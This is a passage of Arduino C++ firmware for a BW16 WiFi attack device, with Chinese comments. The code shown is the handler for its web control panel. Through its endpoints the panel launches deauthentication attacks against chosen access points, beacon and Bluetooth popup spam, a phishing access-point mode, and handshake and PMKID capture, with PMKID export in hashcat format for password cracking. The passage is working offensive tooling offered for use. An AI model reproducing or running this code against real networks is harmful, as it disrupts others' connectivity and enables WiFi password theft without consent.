      String resp = "{\"success\":false,\"message\":\"ssid required\"}";
      String hdr = "HTTP/1.1 400 Bad Request\r\n";
      hdr += "Content-Type: application/json\r\n";
      hdr += "Content-Length: " + String(resp.length()) + "\r\n";
      hdr += "Connection: close\r\n\r\n";
      client.print(hdr);
      client.print(resp);
    }
  } else if (path == "/ota") {
    // A/B 固件升级页(独立轻量页面)
    {
      String body = "";
      body += "<!DOCTYPE html><html lang=\"zh-CN\"><head><meta charset=\"UTF-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>BW16 固件升级</title><style>";
      body += "body{font-family:-apple-system,'PingFang SC',sans-serif;background:#0b1220;color:#e7eefb;max-width:480px;margin:0 auto;padding:16px;font-size:14px}";
      body += ".c{background:#121a2b;border:1px solid #1f2b42;border-radius:12px;padding:14px;margin-bottom:12px}h1{font-size:18px}h2{font-size:15px;margin-bottom:8px}";
      body += ".st{background:#0e1626;border:1px solid #1f2b42;border-radius:10px;padding:10px;margin:8px 0;font-size:13px}";
      body += ".g{color:#86efac}.r{color:#fca5a5}.y{color:#fbbf24}";
      body += "input[type=file]{width:100%;padding:10px;margin:8px 0;background:#0e1626;border:1px solid #1f2b42;border-radius:8px;color:#e7eefb}";
      body += ".btn{width:100%;padding:13px;border:0;border-radius:10px;font-size:15px;font-weight:600;margin-top:8px;cursor:pointer}";
      body += ".b1{background:#2563eb;color:#fff}.b2{background:#dc2626;color:#fff}.b3{background:#334155;color:#fff}";
      body += ".m{color:#8fa0bd;font-size:12px;line-height:1.6;margin-top:6px}.ok{color:#86efac}.err{color:#fca5a5}";
      body += ".pr{height:8px;background:#0e1626;border-radius:4px;margin-top:8px;overflow:hidden}.pf{height:100%;background:#22c55e;width:0%}";
      body += "</style></head><body><h1>🔄 BW16 A/B 固件升级</h1>";
      body += "<div class=\"c\"><h2>📦 槽状态</h2><div class=\"st\" id=\"st\">加载中...</div><div class=\"m\">槽1@0x6000 · 槽2@0x106000 · 设备启动优先槽2</div></div>";
      body += "<div class=\"c\"><h2>⬆ 上传固件(.bin)</h2>";
      body += "<input type=\"file\" id=\"f\" accept=\".bin\"><div class=\"pr\"><div class=\"pf\" id=\"pf\"></div></div>";
      body += "<div id=\"msg\" class=\"m\"></div>";
      body += "<button class=\"btn b1\" onclick=\"up(1)\">⬆ 上传并切换重启</button>";
      body += "<button class=\"btn b3\" onclick=\"up(0)\">仅上传(不切换)</button>";
      body += "<div class=\"m y\">⚠ 将写入<b>非当前运行槽</b>(会覆盖该槽原有固件)。仅上传本页面规定大小以内的标准镜像。</div></div>";
      body += "<div class=\"c\"><h2>↩ 回滚</h2><button class=\"btn b2\" onclick=\"rb()\">回到槽1旧固件(清除槽2签名)</button><div class=\"m\">仅当当前运行在槽2时使用;槽1需有有效固件。</div></div>";
      body += "<div class=\"c\"><div class=\"m\">升级后设备自动重启。重启后再次连接热点即可验证新固件(开机串口横幅会打印版本)。上传过程请勿断电!</div></div>";
      body += "<script>function $i(x){return document.getElementById(x)}";
      body += "fetch('/ota/status').then(r=>r.json()).then(j=>{var run=j.run_slot,s1=j.slot1?'有效':'空',s2=j.slot2?'有效':'空';";
      body += "$i('st').innerHTML='当前运行: <b class=\"g\">槽'+run+'</b> · 槽1: '+(j.slot1?'<span class=\"g\">有效√</span>':'<span class=\"r\">空/无效</span>')+' · 槽2: '+(j.slot2?'<span class=\"g\">有效√</span>':'<span class=\"r\">空/无效</span>')+' · 单个镜像上限: '+Math.round(j.max_img/1024)+'KB';});";
      body += "function up(auto){var f=$i('f').files[0];if(!f){$i('msg').innerHTML='<span class=\"err\">请先选择.bin文件</span>';return;}";
      body += "if(f.size>983040){$i('msg').innerHTML='<span class=\"err\">文件过大('+f.size+'字节), 超过槽容量960KB, 无法OTA升级!</span>';return;}";
      body += "if(!confirm('确认上传 '+f.name+' ('+f.size+'字节) 到非当前槽?\n上传期间请勿断电、勿离开此页面!'))return;";
      body += "$i('msg').textContent='上传写入中,请勿断电...';fetch('/ota/upload?size='+f.size,{method:'POST',body:f})";
      body += ".then(r=>r.json()).then(j=>{if(j.ok){$i('msg').innerHTML='<span class=\"ok\">√ 上传并校验成功! 已写入槽'+j.slot+'</span>';";
      body += "if(auto){$i('msg').innerHTML+='<br>正在切换并重启...';setTimeout(function(){fetch('/ota/apply',{method:'POST'})},800);}}";
      body += "else{$i('msg').innerHTML='<span class=\"err\">失败: '+(j.message||'未知')+'</span>';}})";
      body += ".catch(e=>{$i('msg').innerHTML='<span class=\"err\">连接中断: '+e+'<br>若上传中途中断,目标槽未提交签名,设备不受影响</span>';});}";
      body += "function rb(){if(!confirm('确认清除槽2签名并重启?\n设备将回到槽1的固件(槽1需有效)!'))return;";
      body += "fetch('/ota/rollback',{method:'POST'}).then(r=>r.json()).then(j=>{alert(j.ok?'已清除,设备重启中...':'失败: '+(j.message||''));});}</script></body></html>";
      String hdr = "HTTP/1.1 200 OK\r\n";
      hdr += "Content-Type: text/html; charset=UTF-8\r\n";
      hdr += "Cache-Control: no-store\r\n";
      hdr += "Content-Length: " + String(body.length()) + "\r\n";
      hdr += "Connection: close\r\n\r\n";
      client.print(hdr);
      client.print(body);
    }
  } else if (path == "/ota/status") {
    sendJsonResponse(client, abStatusJson());
  } else if (method == "POST" && path == "/ota/apply") {
    if (!checkAdminAuth(request)) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"需要管理密码(header X-BW16-K)\"}", 403);
      client.stop(); return;
    }
    // 切换到非当前槽(需已上传并提交)
    {
      int runSlot = abRunningSlot();
      int tgtSlot = (runSlot == 1) ? 2 : 1;
      if (!abSlotValid(tgtSlot)) {
        sendJsonResponse(client, "{\"ok\":false,\"message\":\"目标槽没有有效镜像,先上传\"}", 400);
      } else if (runSlot == 2) {
        // 当前在槽2: 清槽2签名 -> 启动器回落到槽1
        abKillSig(2);
        sendJsonResponse(client, "{\"ok\":true,\"message\":\"已切换,设备重启中\",\"boot\":1}");
        delay(500);
        abReboot();
      } else {
        // 当前在槽1: 槽2有效时启动器自动优先槽2
        sendJsonResponse(client, "{\"ok\":true,\"message\":\"已切换,设备重启中\",\"boot\":2}");
        delay(500);
        abReboot();
      }
    }
  } else if (method == "POST" && path == "/ota/rollback") {
    if (!checkAdminAuth(request)) {
      sendJsonResponse(client, "{\"ok\":false,\"message\":\"需要管理密码(header X-BW16-K)\"}", 403);
      client.stop(); return;
    }
    {
      int runSlot = abRunningSlot();
      if (runSlot != 2) {
        sendJsonResponse(client, "{\"ok\":false,\"message\":\"当前已在槽1运行,无需回滚\"}", 400);
      } else if (!abSlotValid(1)) {
        sendJsonResponse(client, "{\"ok\":false,\"message\":\"槽1没有有效固件,无法回滚\"}", 400);
      } else {
        abKillSig(2);
        sendJsonResponse(client, "{\"ok\":true,\"message\":\"已回滚,设备重启中\"}");
        delay(500);
        abReboot();
      }
    }
  } else if (path == "/status") {
    handleStatusRequest(client);
  } else if (path == "/capture") {
    // 快速抓包完成后的下载页面
    sendQuickCapturePage(client);
  } else if (path == "/capture/download") {
    // 下载PCAP文件
    sendPcapDownload(client);
  } else if (path == "/capture/status") {
    // 抓包状态API
    sendCaptureStatus(client);
  } else if (method == "POST" && path == "/stop") {
    // 一键停止：信标/网页解除认证/OLED攻击全部停止
    webStopEverything();
    webBatchDeauthClear();       // [v1.8] 清空批量目标
    restoreApChannel();          // [v1.7] 信道拉回管理AP信道, 热点立刻重新可见
    String resp = "{\"success\":true,\"message\":\"stopped\"}";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: application/json\r\n";
    hdr += "Content-Length: " + String(resp.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(resp);
  } else if (path == "/api/overview") {
    // 综合状态（新版Web后台轮询此接口）
    {
      bool apRunning = web_ui_active || web_test_active;
      String json = "{";
      json += "\"ap_running\":" + String(apRunning ? "true" : "false");
      json += ",\"mode\":\"" + String(web_test_active ? "phishing" : "admin") + "\"";
      json += ",\"ssid\":\"" + jsonEscapeSsid(web_test_active ? web_test_ssid_dynamic : String(WEB_UI_SSID)) + "\"";
      json += ",\"deauth_running\":" + String((deauthAttackRunning || g_webDeauthActive) ? "true" : "false");
      json += ",\"web_deauth_active\":" + String(g_webDeauthActive ? "true" : "false");
      json += ",\"deauth_target\":\"" + jsonEscapeSsid(g_webDeauthTargetName) + "\"";
      json += ",\"deauth_batch\":" + String((int)g_webDeauthTargets.size());
      json += ",\"power_level\":" + String(g_attackPowerLevel);
      json += ",\"perdeauth\":" + String(perdeauth);
      json += ",\"deauth_channel\":" + String(g_webDeauthChannel);
      json += ",\"deauth_frames\":" + String((unsigned long)g_webDeauthCount);
      json += ",\"beacon_running\":" + String(beaconAttackRunning ? "true" : "false");
      json += ",\"beacon_ssid\":\"" + jsonEscapeSsid(g_customBeaconSSID) + "\"";
      json += ",\"scan_count\":" + String((int)scan_results.size());
      json += ",\"scan_done\":" + String(g_scanDone ? "true" : "false");
      json += ",\"scan_pending\":" + String(g_webScanPending ? "true" : "false");
      json += ",\"power_level\":" + String(g_attackPowerLevel);
      json += ",\"perdeauth\":" + String(perdeauth);
      json += ",\"uptime_s\":" + String(millis() / 1000UL);
#if ENABLE_BLE
      json += ",\"ble_mode\":" + String(g_webBleMode);
      json += ",\"ble_label\":\"" + jsonEscapeSsid(g_webBleLabel) + "\"";
#else
      json += ",\"ble_mode\":0";
      json += ",\"ble_label\":\"\"";
#endif
      json += "}";
      sendJsonResponse(client, json);
    }
  } else if (method == "POST" && path == "/scan/refresh") {
    // 网页扫描：优雅停AP -> 异步扫描 -> loop()自动恢复AP
    if (!g_scanDone && !g_webScanPending) {
      stopDNSServer();
      stopWebServer();
      wifi_off();
      delay(200);
      wifi_on(RTW_MODE_STA);
      delay(200);
      g_webScanWentSta = true;
    }
    if (!g_webScanPending) {
      scan_results.clear();
      g_scanDone = false;
      g_webScanPending = true;
      g_webScanStartMs = millis();
      wifi_scan_networks(scanResultHandler, NULL);
    }
    sendJsonResponse(client, "{\"success\":true,\"message\":\"scan started\",\"pending\":true}");
  } else if (path == "/scan/list") {
    // 返回最近一次扫描结果（JSON）
    if (g_webScanPending && !g_scanDone) {
      sendJsonResponse(client, "{\"scanning\":true,\"count\":0,\"list\":[]}");
    } else {
      String json = "{\"scanning\":false,\"count\":" + String((int)scan_results.size()) + ",\"list\":[";
      int shown = 0;
      for (size_t i = 0; i < scan_results.size() && shown < 48; i++) {
        const WiFiScanResult &r = scan_results[i];
        if (shown) json += ",";
        json += "{\"ssid\":\"" + jsonEscapeSsid(r.ssid) + "\"";
        json += ",\"bssid\":\"" + r.bssid_str + "\"";
        json += ",\"channel\":" + String((int)r.channel);
        json += ",\"band\":\"" + String(r.channel >= 36 ? "5G" : "2.4G") + "\"";
        json += ",\"rssi\":" + String((int)r.rssi);
        json += ",\"sec\":\"" + getSecurityName((rtw_security_t)r.security_type) + "\"";
        json += ",\"wpa3\":" + String(isWpa3Security((rtw_security_t)r.security_type) ? "true" : "false");
        json += "}";
        shown++;
      }
      json += "]}";
      sendJsonResponse(client, json);
    }
  } else if (path == "/scan/export") {
    // 导出扫描结果为CSV文本（可下载）
    if (g_webScanPending && g_scanDone) {
      g_webScanPending = false; // loop()会在下一次循环自动恢复AP
    }
    String body = "# BW16 WiFi扫描导出 开机秒数:" + String(millis() / 1000UL) + "\r\n";
    body += "SSID,BSSID,信道,频段,信号dBm,加密,防脱认证\r\n";
    for (size_t i = 0; i < scan_results.size(); i++) {
      const WiFiScanResult &r = scan_results[i];
      body += jsonEscapeSsid(r.ssid) + "," + r.bssid_str + "," + String((int)r.channel) + ",";
      body += String(r.channel >= 36 ? "5G" : "2.4G") + "," + String((int)r.rssi) + ",";
      body += getSecurityName((rtw_security_t)r.security_type) + ",";
      body += String(isWpa3Security((rtw_security_t)r.security_type) ? "是" : "否") + "\r\n";
    }
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: text/plain; charset=UTF-8\r\n";
    hdr += "Content-Disposition: attachment; filename=\"bw16_scan.csv\"\r\n";
    hdr += "Content-Length: " + String(body.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(body);
  } else if (method == "POST" && path == "/ble/beacon") {
    // 网页发起蓝牙信标广播: 参数 cat=0..6
#if ENABLE_BLE
    {
      String body = "";
      int bodyStartPos = request.indexOf("\r\n\r\n");
      if (bodyStartPos >= 0) body = request.substring(bodyStartPos + 4);
      int cat = -1;
      int p = body.indexOf("cat=");
      if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); cat = urlDecode(body.substring(p + 4, e)).toInt(); }
      if (cat >= 0 && cat <= 6) {
        beaconAttackRunning = false;
        becaonstate = 0;
        startWebBleBeacon(cat);
        sendJsonResponse(client, "{\"success\":true,\"message\":\"BLE beacon started\"}");
      } else {
        sendJsonResponse(client, "{\"success\":false,\"message\":\"无效的信标类别\"}", 400);
      }
    }
#else
    sendJsonResponse(client, "{\"success\":false,\"message\":\"当前为稳定版固件,不含蓝牙功能。请刷入全能版(full)\"}", 400);
#endif
  } else if (method == "POST" && path == "/ble/popup") {
    // 网页发起蓝牙弹窗攻击: 参数 type=0..3（iOS弹窗类仅后台可用）
#if ENABLE_BLE
    {
      String body = "";
      int bodyStartPos = request.indexOf("\r\n\r\n");
      if (bodyStartPos >= 0) body = request.substring(bodyStartPos + 4);
      int type = -1;
      int p = body.indexOf("type=");
      if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); type = urlDecode(body.substring(p + 5, e)).toInt(); }
      if (type >= 0 && type <= 3) {
        startWebBlePopup(type);
        sendJsonResponse(client, "{\"success\":true,\"message\":\"BLE popup started\"}");
      } else {
        sendJsonResponse(client, "{\"success\":false,\"message\":\"无效的弹窗类型\"}", 400);
      }
    }
#else
    sendJsonResponse(client, "{\"success\":false,\"message\":\"当前为稳定版固件,不含蓝牙功能。请刷入全能版(full)\"}", 400);
#endif
  } else if (method == "POST" && path == "/ble/stop") {
#if ENABLE_BLE
    stopWebBle();
    sendJsonResponse(client, "{\"success\":true,\"message\":\"BLE stopped\"}");
#else
    sendJsonResponse(client, "{\"success\":true,\"message\":\"稳定版无蓝牙功能,无需停止\"}");
#endif
  } else if (method == "POST" && path == "/attack/deauth") {
    // 网页发起解除认证攻击：参数 bssid、channel、name(可选)
    {
      String body = "";
      int bodyStartPos = request.indexOf("\r\n\r\n");
      if (bodyStartPos >= 0) body = request.substring(bodyStartPos + 4);
      String bssidStr = "", chStr = "", nameStr = "";
      int p = body.indexOf("bssid=");
      if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); bssidStr = urlDecode(body.substring(p + 6, e)); }
      p = body.indexOf("channel=");
      if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); chStr = urlDecode(body.substring(p + 8, e)); }
      p = body.indexOf("name=");
      if (p >= 0) { int e = body.indexOf('&', p); if (e < 0) e = body.length(); nameStr = urlDecode(body.substring(p + 5, e)); }
      uint8_t mac[6];
      int ch = chStr.toInt();
      if (parseMacString(bssidStr, mac) && ch >= 1 && ch <= 165) {
        memcpy(g_webDeauthBssid, mac, 6);
        g_webDeauthChannel = ch;
        g_webDeauthTargetName = nameStr;
        g_webDeauthCount = 0;
        beaconAttackRunning = false;
        becaonstate = 0;
        deauthAttackRunning = true;
        g_webDeauthActive = true;
        startAttackLED();
        sendJsonResponse(client, "{\"success\":true,\"message\":\"web deauth started\",\"warning\":\"攻击期间本设备热点可能短暂不稳定\"}");
      } else {
        sendJsonResponse(client, "{\"success\":false,\"message\":\"参数无效，需要正确的BSSID与信道\"}", 400);
      }
    }
  } else if (method == "POST" && path == "/handshake/scan") {
    // Graceful scan: stop AP services, perform scan, restart AP, results kept
    // 防抖：仅当未在扫描中时才进行
    if (!g_scanDone) {
      // Stop WebUI AP (clients will disconnect briefly)
      stopDNSServer();
      stopWebServer();
      wifi_off();
      delay(200);
      wifi_on(RTW_MODE_STA);
      delay(200);
      g_webScanWentSta = true;
    }
    // Start scan async in the background state variables
    scan_results.clear();
    g_scanDone = false;
    g_webScanPending = true; // 扫描完成后由loop()自动恢复AP
    g_webScanStartMs = millis();   // [v1.7]（修复原版恢复漏洞）
    // unsigned long startMs = millis(); // 未使用的变量
    if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
      // Let loop-side status endpoint report progress
    }
    // Stash a marker that a scan is in progress
    hs_sniffer_running = false; // not used; reuse web_ui_active flag
    String hdr = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
    client.print(hdr);
  } else if (path == "/handshake/scan-status") {
    bool done = g_scanDone;
    String json = String("{\"done\":") + (done?"true":"false") + "}";
    String hdr = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: " + String(json.length()) + "\r\nConnection: close\r\n\r\n";
    client.print(hdr);
    client.print(json);
  } else if (path == "/handshake/scan-results") {
    // Restart AP and return results as HTML（若loop()已自动恢复则跳过）
    if (g_webScanWentSta) {
      wifi_off();
      delay(200);
      wifi_on(RTW_MODE_AP);
      delay(300);
      {
        char channel_str[4];
        sprintf(channel_str, "%d", WEB_UI_CHANNEL);
        if (!WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0)) {
          // fallback attempt without password semantics
          WiFi.apbegin((char*)WEB_UI_SSID, (char*)WEB_UI_PASSWORD, channel_str, 0);
        }
      }
      // 等待IP获取稳定
      IPAddress apIp;
      unsigned long t0 = millis();
      do { apIp = WiFi.localIP(); delay(50); } while (apIp[0]==0 && millis()-t0<2000);
      startWebUIServices(apIp);
      g_webScanPending = false;
      g_webScanWentSta = false;   // [v1.7] 一并清除, 防止loop()再次执行恢复把刚起来的AP又关一遍
    }
    String html;
    html.reserve(1024);
    html += "<table><tr><th>SSID</th><th>BSSID</th><th>CH</th><th>信号</th><th>选择</th></tr>";
    for (size_t i=0;i<scan_results.size() && i<64;i++){
      const WiFiScanResult &r = scan_results[i];
      html += "<tr><td>" + (r.ssid.length()? r.ssid: String("<隐藏>")) + "</td><td>" + r.bssid_str + "</td><td>" + String(r.channel) + "</td><td>" + String(r.rssi) + "</td><td>";
      html += "<button onclick=\"selectNetwork('" + r.bssid_str + "')\">选择</button>";
      html += "</td></tr>";
    }
    html += "</table>";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: text/html; charset=UTF-8\r\n";
    hdr += "Content-Length: " + String(html.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(html);
  } else if (method == "POST" && path.startsWith("/handshake/select")) {
    // parse bssid from query or body
    String bssidStr = "";
    int qpos = path.indexOf('?');
    if (qpos >= 0 && qpos + 1 < (int)path.length()) {
      String qs = path.substring(qpos + 1);
      int p = qs.indexOf("bssid=");
      if (p >= 0) { bssidStr = qs.substring(p + 6); }
    }
    if (bssidStr.length() == 0) {
      int bodyPos = request.indexOf("\r\n\r\n");
      if (bodyPos >= 0) {
        String body = request.substring(bodyPos + 4);
        int k = body.indexOf("bssid=");
        if (k >= 0) { bssidStr = urlDecode(body.substring(k + 6)); }
      }
    }
    hs_has_selection = false;
    if (bssidStr.length() > 0) {
      for (size_t i=0;i<scan_results.size();i++){
        if (scan_results[i].bssid_str == bssidStr) {
          hs_selected_network = scan_results[i];
          hs_has_selection = true;
          break;
        }
      }
    }
    String hdr = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
    client.print(hdr);
  } else if (method == "POST" && path == "/handshake/capture") {
    // Map selection to handshake globals and start
    if (!hs_has_selection) {
      // [v1.9] 未选择目标时明确报错(此前返回空体, 网页无法区分成功/失败)
      sendJsonResponse(client, "{\"success\":false,\"message\":\"请先在扫描列表选择目标(或手动填BSSID)\"}", 400);
      client.stop(); return;
    } else if (hs_has_selection) {
      // Parse mode from body (active|passive|efficient)
      String mode = "active";
      int bodyPos = request.indexOf("\r\n\r\n");
      if (bodyPos >= 0) {
        String body = request.substring(bodyPos + 4);
        int m = body.indexOf("mode=");
        if (m >= 0) {
          int amp = body.indexOf('&', m);
          mode = urlDecode(body.substring(m + 5, amp >= 0 ? amp : body.length()));
        }
      }
      // Populate globals expected by handshake.h
      memcpy(_selectedNetwork.bssid, hs_selected_network.bssid, 6);
      _selectedNetwork.ssid = hs_selected_network.ssid;
      _selectedNetwork.ch = hs_selected_network.channel;
      AP_Channel = String(current_channel);
      // Configure capture mode
      if (mode == "passive") {
        g_captureMode = CAPTURE_MODE_PASSIVE;
        g_captureDeauthEnabled = false;
      } else if (mode == "efficient") {
        g_captureMode = CAPTURE_MODE_EFFICIENT;
        g_captureDeauthEnabled = false; // 不在嗅探窗口发送
      } else if (mode == "pmkid") {
        g_captureMode = CAPTURE_MODE_PASSIVE;
        g_captureDeauthEnabled = false;
        resetPmkidState();
        quick_capture_mode = 3;   // PMKID模式(v1.3)
      } else {
        g_captureMode = CAPTURE_MODE_ACTIVE;
        g_captureDeauthEnabled = true;
      }
      Serial.print("[WebUI] Capture mode: "); Serial.println(mode);
      isHandshakeCaptured = false;
      handshakeDataAvailable = false;
      readyToSniff = true;
      hs_sniffer_running = true;
      // 启动抓包LED控制
      startHandshakeLED();
    }
    String hdr = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
    client.print(hdr);
  } else if (method == "POST" && path == "/handshake/stop") {
    readyToSniff = false;
    hs_sniffer_running = false;
    restoreApChannel();          // [v1.7] 关混杂模式+信道拉回, 否则抓包后热点不可见
    // 恢复WebUI LED状态
    if (web_ui_active) {
      startWebUILED();
    }
    String hdr = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
    client.print(hdr);
  } else if (path == "/handshake/status") {
    size_t savedSize = (size_t)globalPcapData.size();
    bool captured = handshakeDataAvailable || (savedSize > 0) || isHandshakeCaptured;
    String json = "{";
    json += "\"running\":" + String(hs_sniffer_running ? "true":"false") + ",";
    json += "\"captured\":" + String(captured ? "true":"false") + ",";
    json += "\"justCaptured\":" + String(handshakeJustCaptured ? "true":"false") + ",";
    json += "\"hsCount\":" + String((unsigned long)lastCaptureHSCount) + ",";
    json += "\"mgmtCount\":" + String((unsigned long)lastCaptureMgmtCount) + ",";
    json += "\"ts\":" + String((unsigned long)lastCaptureTimestamp) + 
            ",\"pcapSize\":" + String((unsigned long)savedSize) +
            ",\"pmkid\":" + String(g_pmkidValid ? "true" : "false") +
            ",\"pmkidMode\":" + String(quick_capture_mode == 3 ? "true" : "false") + "}";
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: application/json\r\n";
    hdr += "Content-Length: " + String(json.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(json);
    // 消费一次 justCaptured 标志，保证只弹一次
    if (handshakeJustCaptured) handshakeJustCaptured = false;
  } else if (method == "POST" && path == "/handshake/delete") {
    resetGlobalHandshakeData();
    String hdr = "HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n";
    client.print(hdr);
  } else if (path == "/handshake/options") {
    // Return <option> list for dropdown
    String html;
    html.reserve(2048);
    for (size_t i=0;i<scan_results.size() && i<128;i++) {
      const WiFiScanResult &r = scan_results[i];
      String label = (r.ssid.length()? r.ssid: String("<隐藏>"));
      label += String(" | ") + r.bssid_str + String(" | CH") + String(r.channel) + String(" | RSSI ") + String(r.rssi);
      html += String("<option value=\"") + r.bssid_str + String("\">") + label + String("</option>");
    }
    String hdr = "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: " + String(html.length()) + "\r\nConnection: close\r\n\r\n";
    client.print(hdr);
    client.print(html);
  } else if (path == "/handshake/download") {
    // Return PCAP data
    const std::vector<uint8_t> &buf = (globalPcapData.size() > 0) ? globalPcapData : globalPcapData;
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: application/octet-stream\r\n";
    hdr += "Content-Disposition: attachment; filename=\"capture.pcap\"\r\n";
    hdr += "Content-Length: " + String((unsigned long)buf.size()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    if (!buf.empty()) { client.write(buf.data(), buf.size()); }
  } else if (method == "POST" && path == "/stations/start") {
    // Web发起在线客户端探测(v1.3): 目标需已通过 /handshake/select 选择
    if (g_stationScanRunning) {
      String json = "{\"ok\":false,\"message\":\"探测已在进行中\"}";
      sendJsonResponse(client, json);
    } else {
      bool hasTarget = false;
      for (int j = 0; j < 6; j++) { if (_selectedNetwork.bssid[j] != 0) { hasTarget = true; break; } }
      if (!hasTarget) {
        String json = "{\"ok\":false,\"message\":\"请先在抓包页选择目标AP\"}";
        sendJsonResponse(client, json);
      } else {
        resetKnownClientsAll();
        resetPmkidState();
        wext_set_channel(WLAN0_NAME, _selectedNetwork.ch);
        WiFi.disablePowerSave();
        wifi_set_promisc(RTW_PROMISC_ENABLE_2, rtl8720_sniff_callback, 1);
        g_stationScanRunning = true;
        g_webStationScan = true;
        g_webStationEndMs = millis() + 30000UL;
        String json = "{\"ok\":true,\"channel\":" + String(_selectedNetwork.ch) + "}";
        sendJsonResponse(client, json);
      }
    }
  } else if (path == "/stations/status") {
    String json = "{\"running\":" + String(g_stationScanRunning ? "true":"false");
    json += ",\"count\":" + String(knownClientCount);
    json += ",\"stations\":[";
    for (int i = 0; i < knownClientCount && i < 8; i++) {
      if (i) json += ",";
      unsigned long seenAgo = (millis() - knownClientLastSeenMs[i]) / 1000;
      json += "{\"mac\":\"";
      json += macToString((const uint8_t*)knownClients[i], 6);
      json += "\",\"seen\":";
      json += String((unsigned long)seenAgo);
      json += "}";
    }
    json += "]}";
    sendJsonResponse(client, json);
  } else if (method == "POST" && path == "/stations/stop") {
    wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
    restoreApChannel();          // [v1.7]
    g_stationScanRunning = false;
    g_webStationScan = false;
    String json = "{\"ok\":true}";
    sendJsonResponse(client, json);
  } else if (path == "/pmkid/status") {
    String json = "{\"pmkid\":";
    json += g_pmkidValid ? "true" : "false";
    json += ",\"mode\":";
    json += quick_capture_mode;
    json += ",\"rawBytes\":";
    json += (unsigned long)g_pmkidRawFrame.size();
    json += "}";
    sendJsonResponse(client, json);
  } else if (path == "/pmkid/download") {
    // hashcat -m 22000 格式导出(v1.3)
    String line = generatePmkidHashcat22000();
    String hdr = "HTTP/1.1 200 OK\r\n";
    hdr += "Content-Type: text/plain; charset=UTF-8\r\n";
    hdr += "Content-Disposition: attachment; filename=\"pmkid_hashcat22000.txt\"\r\n";
    hdr += "Content-Length: " + String(line.length()) + "\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
    client.print(line);
  } else {
    // 其他路径：重定向到根以触发门户
    String hdr = "HTTP/1.1 302 Found\r\n";
    hdr += "Location: /\r\n";
    hdr += "Cache-Control: no-cache\r\n";
    hdr += "Connection: close\r\n\r\n";
    client.print(hdr);
  }
  
  client.stop();
}

// 发送Web页面
void sendWebPage(WiFiClient& client) {
  // 页面以 gzip 存储(web_admin_gz.h), 浏览器自动解压
  String header = "HTTP/1.1 200 OK\r\n";
  header += "Content-Type: text/html; charset=UTF-8\r\n";
  header += "Content-Encoding: gzip\r\n";
  header += "Cache-Control: public, max-age=300\r\n";
  header += "Content-Length: " + String(WEB_ADMIN_HTML_GZ_LEN) + "\r\n";
  header += "Connection: close\r\n\r\n";
  client.print(header);
  client.write((const char*)WEB_ADMIN_HTML_GZ, WEB_ADMIN_HTML_GZ_LEN);
}


// 处理状态请求
void handleStatusRequest(WiFiClient& client) {
  String json = "{";
  bool apRunning = web_ui_active || web_test_active;
  json += "\"ap_running\":" + String(apRunning ? "true" : "false") + ",";
  json += "\"connected_clients\":" + String(web_client.connected() ? 1 : 0) + ",";
  json += "\"ssid\":\"" + String(web_test_active ? web_test_ssid_dynamic : WEB_UI_SSID) + "\",";
  json += "\"deauth_running\":" + String(deauthAttackRunning ? "true" : "false") + ",";
  json += "\"beacon_running\":" + String(beaconAttackRunning ? "true" : "false");
  json += "}";
  
  String header = "HTTP/1.1 200 OK\r\n";
  header += "Content-Type: application/json\r\n";
  header += "Content-Length: " + String(json.length()) + "\r\n";
  header += "Connection: close\r\n\r\n";
  
  client.print(header);
  client.print(json);
}



// 发送404响应
/* removed: legacy WebUI 404 */
void send404Response(WiFiClient& client) {
  String header = "HTTP/1.1 404 Not Found\r\n";
  header += "Content-Type: text/plain\r\n";
  header += "Connection: close\r\n\r\n";
  
  client.print(header);
  client.print("404 Not Found");
}


// ============ Web UI 攻击执行函数 ============
// 这些函数实现非阻塞的攻击逻辑，复用OLED菜单中的攻击代码

// ============ Web后台扩展：辅助与执行函数 ============
// 将SSID转为安全的JSON字符串（先清理非法字符，再转义引号/反斜杠）
String jsonEscapeSsid(const String& input) {
  String s = sanitizeForDisplay(input);
  String out;
  out.reserve(s.length() + 8);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (c == '"' || c == '\\') { out += '\\'; out += c; }
    else if ((unsigned char)c < 0x20) { out += ' '; }
    else out += c;
  }
  return out;
}

void sendJsonResponse(WiFiClient& client, const String& json) {
  sendJsonResponse(client, json, 200);
}

void sendJsonResponse(WiFiClient& client, const String& json, int code) {
  String hdr = "HTTP/1.1 " + String(code) + (code == 200 ? " OK" : " Bad Request") + "\r\n";
  hdr += "Content-Type: application/json; charset=UTF-8\r\n";
  hdr += "Cache-Control: no-store\r\n";
  hdr += "Content-Length: " + String(json.length()) + "\r\n";
  hdr += "Connection: close\r\n\r\n";
  client.print(hdr);
  client.print(json);
}

// 网页端一键停止：停止所有网页/OLED攻击并复位指示
void webStopEverything() {
  beaconAttackRunning = false;
  becaonstate = 0;
